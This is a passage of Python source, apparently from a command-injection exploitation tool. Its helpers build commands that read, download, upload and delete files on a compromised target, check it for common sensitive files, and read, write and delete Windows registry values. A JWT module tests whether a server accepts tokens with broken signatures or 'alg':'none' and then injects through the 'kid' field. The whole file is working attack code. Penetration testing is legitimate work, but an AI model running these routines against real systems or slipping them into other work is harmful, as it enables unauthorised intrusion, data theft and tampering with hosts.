  content = content.replace("`", "\\`")
  content = content.replace("%", "%%")
  # Parted by empty quotes from the hex digits behind it, or a target that URL-decodes the value reads them as one byte.
  content = re.sub(r"%(?=[0-9a-fA-F]{2})", "%\"\"", content)
  content = content.replace(settings.END_LINE.LF, "\\n")
  content = content.replace(settings.END_LINE.CR, "\\r")
  # A dash in front would be read as an option of the command that prints it.
  if content.startswith("-"):
    content = "\\\\055" + content[1:]
  return content

"""
Add new "cmd /c"
"""
def add_new_cmd(cmd):
  cmd = "cmd /c " + cmd
  return cmd

"""
Escape single quoted cmd
"""
def escape_single_quoted_cmd(cmd):
  cmd = cmd.replace("'","\\'")
  return cmd

"""
Find filename
"""
def find_filename(dest_to_write, content):
  norm_dest = dest_to_write.replace("\\", "/")
  dirpath = os.path.dirname(norm_dest)
  fname = norm_dest
  tmp_fname = (dirpath + "/" if dirpath else "") + os.path.basename(norm_dest) + "_tmp"
  if settings.TARGET_OS == settings.OS.WINDOWS:
    cmd = settings.WIN_FILE_WRITE_OPERATOR  + win_powershell_path(tmp_fname) + settings.SINGLE_WHITESPACE + "'" + content + "'"
  else:
    cmd = settings.FILE_WRITE + content + settings.FILE_WRITE_OPERATOR + tmp_fname
  return fname, tmp_fname, cmd

"""
Decode base 64 encoding
"""
def win_decode_b64_enc(fname, tmp_fname):
  cmd = settings.CERTUTIL_DECODE_CMD + win_cmd_path(tmp_fname) + settings.SINGLE_WHITESPACE + win_cmd_path(fname)
  return cmd

"""
Add command substitution on provided command
"""
def add_command_substitution(cmd):
  cmd = "echo $(" + cmd + ")"
  return cmd

"""
Remove command substitution on provided command
"""
def remove_command_substitution(cmd):
  cmd = cmd.replace("echo $(", "").replace(")", "")
  return cmd

# The command with its brackets taken out, where the carrier cannot hold them.
def remove_parenthesis(cmd):
  cmd = cmd.replace("(", "").replace(")", "")
  return cmd

"""
Write the file content
"""
def write_content(content, dest_to_write):
  content = quoted_cmd(content)
  if settings.TARGET_OS == settings.OS.WINDOWS:
    cmd = settings.WIN_FILE_WRITE_OPERATOR  + win_powershell_path(dest_to_write) + settings.SINGLE_WHITESPACE + "'" + content + "'"
  else:
    cmd = settings.FILE_WRITE + content + settings.FILE_WRITE_OPERATOR + quoted_path(dest_to_write)
  return cmd

"""
Where a command's output goes. The deletion of the output file itself writes to none, as Windows keeps a file that is still open.
"""
def output_redirection(cmd, path, output_file):
  if settings.TARGET_OS == settings.OS.WINDOWS and cmd.startswith(settings.WIN_DEL) and cmd.endswith(output_file):
    return ""
  return settings.FILE_WRITE_OPERATOR + path

"""
Delete filename
"""
def delete_tmp(tmp_fname):
  cmd = settings.WIN_DEL + win_powershell_path(tmp_fname)
  return cmd

"""
Check if file exists.
"""
def check_file(remote_file_path):
  if settings.TARGET_OS == settings.OS.WINDOWS:
    cmd = settings.FILE_LIST_WIN + win_powershell_path(remote_file_path)
  else:
    cmd = settings.FILE_LIST + quoted_path(remote_file_path)
    cmd = add_command_substitution(cmd)
  return cmd

"""
The size of a file on the target, through the same path helpers as 'check_file()'.
"""
def check_file_size(remote_file_path):
  if settings.TARGET_OS == settings.OS.WINDOWS:
    cmd = settings.FILE_SIZE_WIN + win_powershell_path(remote_file_path) + ").Length"
  else:
    cmd = settings.FILE_SIZE + quoted_path(remote_file_path)
    cmd = add_command_substitution(cmd)
  return cmd

"""
The '--common-files' candidate paths, filtered to the ones shaped for the target's own OS - a
drive-letter path is never tried on a Unix-like target, nor an absolute Unix one on Windows.
"""
def common_files_candidates():
  try:
    with open(settings.COMMON_FILES_LIST, "r", encoding=settings.DEFAULT_CODEC) as candidates:
      lines = [line.strip() for line in candidates if line.strip() and not line.startswith("#")]
  except IOError:
    return []
  if settings.TARGET_OS == settings.OS.WINDOWS:
    return [path for path in lines if re.match(r"^[A-Za-z]:[\\/]", path)]
  return [path for path in lines if path.startswith("/")]

"""
Whether 'check_file()' says the path exists - 'Test-Path' answers in words ('True'/'False'), which
'if shell:' alone would read as existing either way, so the word itself is what is compared here.
"""
def path_exists_on_target(shell):
  if settings.TARGET_OS == settings.OS.WINDOWS:
    return str(shell).strip() == "True"
  return bool(shell)

"""
Report the '--common-files' findings.
"""
def print_common_files(found, filename):
  if found:
    info_msg = "Found " + str(len(found)) + " common file" + ('s', '')[len(found) == 1] + " on the target:"
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
    for path in found:
      file_line = "[*] '" + path + "'"
      settings.print_data_to_stdout(file_line)
      logs.add_line(filename, file_line, group="common-files")
      logs.report_add_enumeration("common_files", path)
  else:
    info_msg = "None of the common files checked for were found on the target."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))

"""
Where in the request a token could be carried, each named as it is reported. Parameters first, then
the headers - the same order the token is looked for in.
"""
def _jwt_carriers(url):
  return (("GET parameter", url, None),
          ("POST parameter", menu.options.data, "data"),
          ("Cookie parameter", menu.options.cookie, "cookie"),
          ("'Host' header", menu.options.host, "host"),
          ("'Referer' header", menu.options.referer, "referer"),
          ("'User-Agent' header", menu.options.agent, "agent"),
          ("'Authorization' header", menu.options.auth_cred, "auth_cred"),
          ("extra header", menu.options.header, "header"),
          ("extra header", menu.options.headers, "headers"))

"""
The name of the parameter carrying this token, where it rides in one written 'name=value'.
"""
def _jwt_parameter(value, token):
  value = value or ""
  # A URL carries its parameters after the '?', and everything before it is not one of them.
  if "?" in value:
    value = value.split("?", 1)[1]
  for pair in re.split(r"[&;]", value):
    name, separator, carried = pair.strip().partition("=")
    if separator and token in carried:
      return name.strip()
  return None

"""
The first token the request carries, with where it was found and the parameter carrying it.
"""
def _locate_jwt(url):
  for where, value, option in _jwt_carriers(url):
    for token in jwt_audit.find(value):
      return where, token, _jwt_parameter(value, token), option
  return None, None, None, None

"""
The extra header carrying this token, as 'name: value'.
"""
def _jwt_header(option, token):
  if option == "auth_cred":
    lines = [settings.AUTHORIZATION + ": Bearer " + menu.options.auth_cred] if str(menu.options.auth_type).lower() == settings.AUTH_TYPE.BEARER else []
  elif option in ("header", "headers"):
    lines = getattr(menu.options, option).split(settings.END_LINE.ESCAPED_LF)
  else:
    lines = []
  for line in lines:
    name, _, value = line.partition(":")
    if token in value:
      return name.strip() + ": " + value.strip()
  return None

"""
Whether the place carrying the token is one this run tests: not where a marker names another, and not where an option leaves it out.
"""
def _jwt_place_tested(place, parameter, option, token):
  carried = getattr(menu.options, option) if option else ""
  if settings.CUSTOM_INJECTION_MARKER and token + settings.CUSTOM_INJECTION_MARKER_CHAR not in str(carried):
    return False
  if settings.PARAM_FILTER_PLACES and place.upper() not in settings.PARAM_FILTER_PLACES:
    return False
  return not (menu.options.param_exclude and any(re.search(menu.options.param_exclude, _, re.I) for _ in (parameter, place)))

"""
The page the target answers with when the token is this one, or None where the request did not come
back. The carrier is put back exactly as it was either way - every other check reads it afterwards.
"""
def _jwt_page(url, http_request_method, option, token, replacement):
  from src.core.requests import headers
  restore = getattr(menu.options, option) if option else None
  try:
    if option:
      setattr(menu.options, option, str(restore).replace(token, replacement))
      target = url
    else:
      target = url.replace(token, replacement)
    data = settings.USER_DEFINED_POST_DATA.replace(token, replacement) if settings.USER_DEFINED_POST_DATA else None
    request = _urllib.request.Request(target, data.encode(settings.DEFAULT_CODEC, errors=settings.RAW_BYTE_HANDLER) if data else None, method=http_request_method)
    headers.do_check(request)
    try:
      response = headers.send_raw(request)
    except _urllib.error.HTTPError as err:
      # A refusal is the answer being asked for, status and page both.
      response = err
    return str(response.getcode()) + settings.END_LINE.LF + decode_page_body(response.read(), response)
  except Exception:
    return None
  finally:
    if option:
      setattr(menu.options, option, restore)

"""
A way to tell a token the target accepted from one it refused, or None where it answers both alike.

Asked with something that is not a token at all, rather than with a token whose signature is wrong:
a target that refuses the first but takes the second is exactly the target worth reporting, and
building the oracle out of a wrong signature would have called that target indistinguishable and
said nothing about it. What this separates is a target that gates on the token from one that never
reads it - and only where it does gate can an answer below mean anything.
"""
def _jwt_oracle(url, http_request_method, option, token):
  accepted = _jwt_page(url, http_request_method, option, token, token)
  if accepted is None:
    return None
  refused = _jwt_page(url, http_request_method, option, token, settings.JWT_NON_TOKEN)
  if refused is None:
    return None
  if comparable_page(accepted) == comparable_page(refused):
    return None
  return comparable_page(accepted)

"""
Emit findings most-severe first. A finding that names something worth testing is marked a candidate,
one read straight off the token is marked confirmed - and only a real weakness is a warning.
"""
def _report_jwt(findings, filename):
  if not findings:
    info_msg = "No JSON Web Token weaknesses found."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
    return

  for finding_id, severity, summary, detail in sorted(findings, key=lambda _: jwt_audit.SEVERITY_RANK.get(_[1], 9)):
    marker = "candidate" if finding_id in jwt_audit.CANDIDATES else "confirmed"
    message = "JWT " + marker + " [" + severity + "]: " + summary + " (" + detail + ")."
    if severity == "info":
      settings.print_data_to_stdout(settings.print_info_msg(message))
    else:
      settings.print_data_to_stdout(settings.print_warning_msg(message))
    logs.add_line(filename, message, group="jwt")

"""
Say once that the request carries a token, without being asked to look - the switch that examines it
properly is named rather than assumed, so a run nobody asked for stays to a line.
"""
def jwt_heuristic(url, filename):
  if settings.JWT_CHECKED or menu.options.jwt:
    return
  settings.JWT_CHECKED = True

  where, token, _parameter, _option = _locate_jwt(url)
  if not token:
    return

  info_msg = "Heuristic (JWT) test shows that the request carries a JSON Web Token (re-run with the '--jwt' switch)."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  for _, severity, summary, detail in jwt_audit.audit(token):
    message = "JWT weakness (" + severity + "): " + summary + "."
    settings.print_data_to_stdout(settings.print_info_msg(message))
    logs.add_line(filename, message, group="jwt")

"""
Report what the request's own token declares, read from the request as it stands and answered
offline. Where it names a 'kid', the parameter carrying it is then marked so the run tests that
field - nothing is signed for that, the token is rebuilt around each payload as it arrived.
"""
def scan_jwts(url, filename, http_request_method=settings.HTTPMETHOD.GET):
  where, token, parameter, option = _locate_jwt(url)
  if not token:
    warn_msg = "No JSON Web Token found in the request (looked in the GET/POST/cookie parameters and the HTTP headers)."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    return

  data = jwt_audit.parse(token)
  info_msg = "Found a JSON Web Token in the " + where + " (algorithm '" + str(data["header"].get("alg") or "none") + "')."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  logs.add_line(filename, "JWT (" + where + "): " + token, group="jwt")

  findings = jwt_audit.audit(token)

  """
  What the target itself says about the token, which is the half the token cannot say on its own.

  A target that never reads the signature answers a broken one exactly as it answers the real one -
  so the two are asked for, and where they come back alike there is no answer to read and nothing
  below is concluded. Nothing is signed for any of this: a signature is made unusable or dropped.
  """
  accepted = _jwt_oracle(url, http_request_method, option, token)
  if accepted is None:
    warn_msg = "The target answers the same whether the token is sent or not, so what it would make of a tampered one cannot be told apart (what the token itself declares still stands)."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  else:
    broken = _jwt_page(url, http_request_method, option, token, jwt_audit.break_signature(token))
    if broken is not None and comparable_page(broken) == accepted:
      findings.append(("signature-not-verified", "critical", "the target accepts a token whose signature cannot be valid",
                       "its claims are taken as read, so any of them can be restated"))
    unsigned = _jwt_page(url, http_request_method, option, token, jwt_audit.strip_signature(token))
    if unsigned is not None and comparable_page(unsigned) == accepted:
      findings.append(("alg-none-accepted", "critical", "the target accepts an unsigned ('alg':'none') token",
                       "its claims are taken as read, so any of them can be restated"))

  _report_jwt(findings, filename)

  """
  A 'kid' named as worth testing is then actually tested, rather than left for the operator to wire
  up by hand - the parameter carrying the token is marked as carrying its 'kid', so every technique
  the run would use goes at that field with the rest of the token kept as it arrived.
  """
  header = None if parameter else _jwt_header(option, token)
  place = settings.CUSTOM_HEADER_PLACE if header else where.split(settings.SINGLE_WHITESPACE)[0]
  parameter = header.split(":", 1)[0].lower() if header else parameter
  if "kid" in data["header"] and parameter and is_parameter_testable(parameter) and not named_encoding(parameter, token) and _jwt_place_tested(place, parameter, option, token):
    settings.PARAMETER_ENCODINGS[parameter] = settings.ENCODING_JWT_KID
    # Cookies wait for a higher level, so the one carrying the token is named to be tested at this one.
    if option == "cookie" and settings.INJECTION_LEVEL < settings.COOKIE_INJECTION_LEVEL and not settings.CUSTOM_INJECTION_MARKER:
      settings.JWT_KID_COOKIE = parameter
    # So does a header, unless the user marked it.
    elif header and not settings.CUSTOM_INJECTION_MARKER:
      settings.JWT_KID_HEADER = header
    info_msg = "Testing the '" + parameter + "' parameter as the token's 'kid' from here on."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))

"""
File content to read.
"""
def file_content_to_read(file_to_read=None, announce=True):
  file_to_read = file_to_read or menu.options.file_read
  if announce:
    info_msg = "Fetching the contents of the file '"
    info_msg += file_to_read + "'."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  if settings.TARGET_OS == settings.OS.WINDOWS:
    cmd = settings.WIN_FILE_READ + win_powershell_path(file_to_read)
  else:
    if settings.EVAL_BASED_STATE:
      cmd = "(" + settings.FILE_READ + quoted_path(file_to_read) + ")"
    else:
      cmd = settings.FILE_READ + quoted_path(file_to_read)
  return cmd, file_to_read

"""
Cheap pre-check for file existence/non-emptiness before full extraction.
"""
def file_readable(separator, timesec, http_request_method, url, vuln_parameter, whitespace, prefix, suffix, url_time_response, file_to_read, technique):
  if settings.TARGET_OS == settings.OS.WINDOWS:
    return True
  if technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
    payloads = time_based_payloads()
  else:
    payloads = tempfile_based_payloads()
  payload = payloads.condition_check(separator, "-s " + quoted_path(file_to_read), timesec, http_request_method)
  if payload is None:
    return True
  exec_time, _, _, _, _ = requests.perform_injection(prefix, suffix, whitespace, payload, vuln_parameter, http_request_method, url)
  return time_related_shell(exec_time, timesec)

"""
File read status
"""
def file_read_status(shell, file_to_read, filename):
  if shell:
    label = "File contents"
    settings.print_data_to_stdout(settings.print_retrieved_data(label, shell))
    logs.add_line(filename, "Extracted content of the file '" + file_to_read + "': " + shell, group="file:" + file_to_read)
    logs.report_add_file(file_to_read, shell)
  else:
    warn_msg = "Retrieved no content for the file '" + file_to_read + "'. "
    warn_msg += "This could mean the file does not exist, is empty, or you do not have permission to read it."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Build the final destination path for file write operations.
"""
def check_destination(destination, where=None):
  where = where or menu.options.file_write
  # Normalize path separators before splitting.
  normalized = destination.replace("\\", "/")
  # A destination with no trailing filename is a directory, so append the local filename.
  if os.path.split(normalized)[1] == "":
    resolved = os.path.split(normalized)[0].rstrip("/") + "/" + os.path.split(where)[1]
  else:
    resolved = destination
  return resolved

"""
Write the content of a local file to a remote destination.
"""
def check_file_to_write(file_to_write=None, dest=None):
  file_to_write = file_to_write or menu.options.file_write
  if not os.path.exists(file_to_write):
    err_msg = "The specified local file '" + file_to_write + "' does not exist."
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)

  if os.path.isfile(file_to_write):
    try:
      with open(file_to_write, 'r', encoding=settings.DEFAULT_CODEC, newline='') as content_file:
        content = content_file.read()
    except (OSError, UnicodeDecodeError) as err:
      err_msg = "Unable to read the local file '" + file_to_write + "' (" + str(err) + "). "
      err_msg += "Note that '--file-write' does not support binary files."
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)
    if settings.TARGET_OS == settings.OS.WINDOWS:
      import base64
      content = base64.b64encode(content.encode(settings.DEFAULT_CODEC)).decode()
    else:
      content = escape_file_content(content)
  else:
    warn_msg = "The specified path '" + file_to_write + "' is not a file."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
    raise SystemExit()

  dest_to_write = check_destination(destination=dest or menu.options.file_dest, where=file_to_write)
  info_msg = "Attempting to write the contents of file '"
  info_msg += file_to_write + "' to the remote directory '" + dest_to_write + "'."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  return file_to_write, dest_to_write, content

"""
Display the result of an attempted file write to the remote target, read off the size 'check_file_size()' printed.
"""
def file_write_status(shell, dest_to_write, local_size):
  remote_size = str(shell or "").strip()
  if shell and settings.INCOMPLETE_OUTPUT:
    warn_msg = "The write to '" + dest_to_write + "' could not be verified - the confirmation "
    warn_msg += "output came back incomplete."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    return False
  elif remote_size.isdigit() and int(remote_size) == local_size:
    info_msg = "The file has been successfully created in remote directory: '" + dest_to_write + "'."
    settings.print_data_to_stdout(settings.print_bold_info_msg(info_msg))
    return True
  elif remote_size.isdigit():
    warn_msg = "The file '" + dest_to_write + "' on the target is '" + str(int(remote_size)) + "' bytes against '"
    warn_msg += str(local_size) + "' bytes locally, so it was not written as it is."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    return False
  else:
    warn_msg = "The file does not appear to exist in the remote directory '" + dest_to_write + "'. "
    warn_msg += "This could mean the write failed, or you do not have permission to write to that directory."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    return False

"""
Remove a file '--cleanup' just confirmed this run wrote to the target, through the given
execute_cmd(cmd) -> output callback - called right after the write, not deferred.
"""
def cleanup_remote_file(execute_cmd, path):
  info_msg = "Cleaning up the file written to '" + path + "'."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  if settings.TARGET_OS == settings.OS.WINDOWS:
    cmd = settings.WIN_DEL + win_powershell_path(path)
  else:
    cmd = settings.DEL + quoted_path(path)
  execute_cmd(cmd)
  if path_exists_on_target(execute_cmd(check_file(path))):
    warn_msg = "The file '" + path + "' still appears to exist on the target. Remove it by hand."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  else:
    info_msg = "The file '" + path + "' has been removed from the target."
    settings.print_data_to_stdout(settings.print_bold_info_msg(info_msg))

"""
Write a local file to the target, through the given execute_cmd(cmd) -> output callback.
"""
def upload_file(execute_cmd, file_to_write, dest_to_write, content):
  if settings.TARGET_OS == settings.OS.WINDOWS:
    fname, tmp_fname, cmd = find_filename(dest_to_write, content)
    execute_cmd(cmd)
    execute_cmd(win_decode_b64_enc(fname, tmp_fname))
    execute_cmd(delete_tmp(tmp_fname))
    shell = execute_cmd(check_file_size(dest_to_write))
  else:
    execute_cmd(write_content(content, dest_to_write))
    shell = execute_cmd(remove_command_substitution(check_file_size(dest_to_write)))
  return file_write_status(shell, dest_to_write, os.path.getsize(file_to_write))

"""
Read a file from the target, through the given execute_cmd(cmd) -> output callback.
"""
def download_file(execute_cmd, file_to_read, filename, announce=True):
  cmd, file_to_read = file_content_to_read(file_to_read, announce)
  shell = execute_cmd(remove_command_substitution(cmd))
  file_read_status(shell, file_to_read, filename)
  return shell

"""
Split an interactive "download"/"upload" command into its two path arguments.
"""
def shell_transfer_args(cmd, usage):
  try:
    args = shlex.split(cmd)[1:]
  except ValueError:
    args = cmd.split()[1:]
  if len(args) != 2:
    settings.print_data_to_stdout(settings.print_error_msg("Usage: " + usage))
    return None, None
  return args[0], args[1]

"""
Read a file from the target as base64, so its exact bytes survive the transfer - returns None
when the target cannot produce it (no "base64" available, unreadable file, ...).
"""
def download_file_bytes(execute_cmd, remote_file):
  if settings.TARGET_OS == settings.OS.WINDOWS:
    cmd = settings.WIN_FILE_READ_B64 + remote_file.replace("\\", "\\\\") + "'))\""
  else:
    cmd = settings.FILE_READ_B64 + quoted_path(remote_file)
  encoded = execute_cmd(cmd)
  if not encoded:
    return None, False
  try:
    return base64.b64decode("".join(str(encoded).split()), validate=True), True
  except Exception:
    return None, True

"""
A file's exact contents, fetched as base64 so that nothing the page does to whitespace can reach
them - or (None, False) where the target cannot produce it, leaving the plain read to be tried.

Only where the whole answer arrives at once. A technique that reads a byte at a time pays for every
one of them, and base64 is a third longer than what it carries.
"""
def file_read_encoded(execute_cmd, file_to_read, technique=None):
  # The one carrying this command, where the caller knows it. What is left in 'CURRENT_TECHNIQUE'
  # is whichever was last announced while the parameter was being tested, which says nothing about
  # what is running now - a read asked for after detection is carried by whichever technique was
  # confirmed, and reading the wrong name here refuses the encoded form to a technique that can
  # produce it, leaving the file to arrive through the page with its whitespace folded away.
  technique = technique if technique is not None else settings.current_technique()
  if technique not in (settings.INJECTION_TECHNIQUE.RESULTS_BASED, settings.INJECTION_TECHNIQUE.DYNAMIC_CODE):
    return None, False
  if settings.TARGET_OS == settings.OS.WINDOWS:
    cmd = settings.WIN_FILE_READ_B64 + file_to_read.replace("\\", "\\\\") + "'))\""
  else:
    cmd = settings.FILE_READ_B64 + quoted_path(file_to_read)
  try:
    encoded, fresh = execute_cmd(cmd)
  except Exception:
    return None, False
  if not encoded:
    return None, False
  try:
    content = base64.b64decode("".join(str(encoded).split()), validate=True)
  except Exception:
    return None, False
  try:
    return content.decode(settings.DEFAULT_CODEC), fresh
  except UnicodeDecodeError:
    return content.decode(settings.DEFAULT_CODEC, "replace"), fresh

"""
Download a file from the target host to the local machine ("download <remote> <local>").
"""
def shell_download(execute_cmd, cmd, filename):
  remote_file, local_file = shell_transfer_args(cmd, "download /path/to/remote/file /path/to/local/file")
  if not remote_file:
    return
  if os.path.isdir(local_file):
    local_file = os.path.join(local_file, os.path.basename(remote_file.replace("\\", "/").rstrip("/")))

  if settings.TIME_RELATED_ATTACK:
    # These techniques recover output character by character and report any they could not
    # get, so base64 would turn a single missing character into a corrupt file - and cost a
    # third more characters to extract.
    warn_msg = "Recovering the output costs several requests per character, so this may take "
    warn_msg += "a while and the file's original formatting is not preserved."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    text = download_file(execute_cmd, remote_file, filename)
    if not text:
      return
    content = str(text).encode(settings.DEFAULT_CODEC, errors="replace")
  else:
    info_msg = "Fetching the contents of the file '" + remote_file + "'."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
    content, produced_output = download_file_bytes(execute_cmd, remote_file)
    if content is None and produced_output:
      err_msg = "The contents of '" + remote_file + "' could not be decoded, so the file was not written."
      settings.print_data_to_stdout(settings.print_error_msg(err_msg))
      return
    if content is None:
      # No usable base64 on the target - a plain read costs one more request here, of a file already said to be fetched.
      text = download_file(execute_cmd, remote_file, filename, announce=False)
      if not text:
        return
      content = str(text).encode(settings.DEFAULT_CODEC, errors="replace")

  try:
    with open(local_file, "wb") as output_file:
      output_file.write(content)
  except OSError as err:
    err_msg = "Unable to write the local file '" + local_file + "' (" + str(err) + ")."
    settings.print_data_to_stdout(settings.print_error_msg(err_msg))
    return

  logs.report_add_file(remote_file, local_file)
  if settings.INCOMPLETE_OUTPUT:
    err_msg = "The file '" + remote_file + "' was written to '" + local_file + "' (" + str(len(content))
    err_msg += " bytes) but is incomplete - the characters listed above are unresolved, and stand in it as '"
    err_msg += settings.UNRESOLVED_CHAR + "'."
    settings.print_data_to_stdout(settings.print_error_msg(err_msg))
    return
  info_msg = "The file '" + remote_file + "' has been successfully downloaded to '" + local_file
  info_msg += "' (" + str(len(content)) + " bytes)."
  settings.print_data_to_stdout(settings.print_bold_info_msg(info_msg))

"""
Upload a file from the local machine to the target host ("upload <local> <remote>").
"""
def shell_upload(execute_cmd, cmd):
  local_file, remote_file = shell_transfer_args(cmd, "upload /path/to/local/file /path/to/remote/file")
  if not local_file:
    return
  try:
    file_to_write, dest_to_write, content = check_file_to_write(local_file, remote_file)
  except SystemExit:
    return
  upload_file(execute_cmd, file_to_write, dest_to_write, content)

"""
Run the standard file-access checks via the given execute_cmd(cmd) -> output callback - the shared logic behind any module's own file-access entry point (see shellshock.py).
"""
def run_file_access(execute_cmd, filename):
  ran = False

  if menu.options.file_write:
    ran = True
    file_to_write, dest_to_write, content = check_file_to_write()
    written = upload_file(execute_cmd, file_to_write, dest_to_write, content)
    if written and menu.options.cleanup:
      cleanup_remote_file(execute_cmd, dest_to_write)

  if menu.options.file_read:
    ran = True
    download_file(execute_cmd, None, filename)

  if menu.options.common_files:
    ran = True
    candidates = common_files_candidates()
    if candidates:
      info_msg = "Checking for " + str(len(candidates)) + " common file" + ('s', '')[len(candidates) == 1] + " on the target."
      settings.print_data_to_stdout(settings.print_info_msg(info_msg))
      found = [path for path in candidates if path_exists_on_target(execute_cmd(check_file(path)))]
      print_common_files(found, filename)

  if ran:
    settings.FILE_ACCESS_DONE = True

"""
Build the 'reg query' command for the key/value named with '--reg-key'/'--reg-value'.
"""
def registry_read_cmd():
  key = menu.options.reg_key
  value = menu.options.reg_value
  info_msg = "Fetching the registry value '" + value + "' of the key '" + key + "'."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  cmd = settings.WIN_REG_QUERY + "\"" + key + "\" /v \"" + value + "\""
  return cmd, key, value

"""
Pick the value's data out of 'reg query' output, which lists it alongside its type on the same line as the value's name.
"""
def registry_read_status(shell, key, value, filename, newline_first=False):
  if settings.VERBOSITY_LEVEL == 0 and newline_first:
    settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
  denied = shell and any(phrase.lower() in str(shell).lower() for phrase in settings.REG_ACCESS_DENIED)
  # 'reg' names a key or value it could not find, so where it said that, which of the two reasons
  # applies was established and is not left to the reader to guess between.
  missing = shell and any(phrase.lower() in str(shell).lower() for phrase in settings.REG_VALUE_NOT_FOUND)
  match = re.search(r"^\s*" + re.escape(value) + r"\s+(REG_\S+)\s+(.*?)\s*$", str(shell), re.MULTILINE) if shell else None
  if match:
    reg_type, data = match.group(1), match.group(2)
    label = "Registry value"
    settings.print_data_to_stdout(settings.print_retrieved_data(label, data))
    logs.add_line(filename, "Registry '" + key + "\\" + value + "' (" + reg_type + "): " + data, group="registry")
    logs.report_add_enumeration("registry", {"key": key, "value": value, "type": reg_type, "data": data})
  elif denied:
    warn_msg = "It seems you do not have permission to read the registry key '" + key + "'."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  elif missing:
    # Which of the two is absent is not said, because 'reg' does not say it either.
    warn_msg = "The target has no registry key '" + key + "', or no value '" + value + "' under it."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  else:
    warn_msg = "Retrieved no data for the registry value '" + value + "' of the key '" + key + "'. "
    warn_msg += "This could mean the key/value does not exist, or you do not have permission to read it."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Build the 'reg add' command for the key/value/data/type named with '--reg-key'/'--reg-value'/'--reg-data'/'--reg-type'.
"""
def registry_write_cmd():
  key = menu.options.reg_key
  value = menu.options.reg_value
  data = menu.options.reg_data
  reg_type = menu.options.reg_type
  info_msg = "Attempting to write the registry value '" + value + "' of the key '" + key + "'."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  cmd = settings.WIN_REG_ADD + "\"" + key + "\" /v \"" + value + "\" /t " + reg_type + " /d \"" + data + "\" /f"
  return cmd, key, value

"""
Display the result of an attempted registry write to the remote target.
"""
def registry_write_status(shell, key, value, newline_first=False):
  if settings.VERBOSITY_LEVEL == 0 and newline_first:
    settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
  if shell and any(phrase.lower() in str(shell).lower() for phrase in settings.REG_ACCESS_DENIED):
    warn_msg = "It seems you do not have permission to write to the registry key '" + key + "'."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    return False
  elif shell and "operation completed successfully" in str(shell).lower():
    info_msg = "The registry value '" + value + "' has been successfully written to the key '" + key + "'."
    settings.print_data_to_stdout(settings.print_bold_info_msg(info_msg))
    return True
  else:
    warn_msg = "The registry value '" + value + "' does not appear to have been written to the key '" + key + "'. "
    warn_msg += "This could mean the write failed, or you do not have permission to write to that key."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    return False

"""
Remove a registry value (or whole key) '--cleanup' just confirmed this run wrote to the target,
through the given execute_cmd(cmd) -> output callback - called right after the write, not deferred.
"""
def cleanup_registry_value(execute_cmd, key, value):
  target = "value '" + value + "' of the key '" + key + "'" if value else "key '" + key + "'"
  info_msg = "Cleaning up the registry " + target + "."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  shell = execute_cmd(registry_delete_cmd_for(key, value))
  if shell and "operation completed successfully" in str(shell).lower():
    info_msg = "The registry " + target + " has been removed from the target."
    settings.print_data_to_stdout(settings.print_bold_info_msg(info_msg))
  else:
    warn_msg = "The registry " + target + " does not appear to have been removed. Remove it by hand."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
The 'reg delete' command for a given key, or the single value of it named by 'value'.
"""
def registry_delete_cmd_for(key, value):
  cmd = settings.WIN_REG_DEL + "\"" + key + "\""
  # With no value named, 'reg delete' takes the bare key as the whole key to remove - '/va' would
  # only clear its values and leave the key itself standing, which is not what "delete the key" means.
  if value:
    cmd += " /v \"" + value + "\""
  cmd += " /f"
  return cmd

"""
Build the 'reg delete' command for the key named with '--reg-key', or the single value named with '--reg-value'.
"""
def registry_delete_cmd():
  key = menu.options.reg_key
  value = menu.options.reg_value
  target = "value '" + value + "' of the key '" + key + "'" if value else "key '" + key + "'"
  info_msg = "Attempting to delete the registry " + target + "."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  return registry_delete_cmd_for(key, value), key, value

"""
Display the result of an attempted registry deletion on the remote target.
"""
def registry_delete_status(shell, key, value, newline_first=False):
  if settings.VERBOSITY_LEVEL == 0 and newline_first:
    settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
  target = "value '" + value + "' of the key '" + key + "'" if value else "key '" + key + "'"
  if shell and any(phrase.lower() in str(shell).lower() for phrase in settings.REG_ACCESS_DENIED):
    warn_msg = "It seems you do not have permission to delete the registry " + target + "."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  elif shell and "operation completed successfully" in str(shell).lower():
    info_msg = "The registry " + target + " has been successfully deleted."
    settings.print_data_to_stdout(settings.print_bold_info_msg(info_msg))
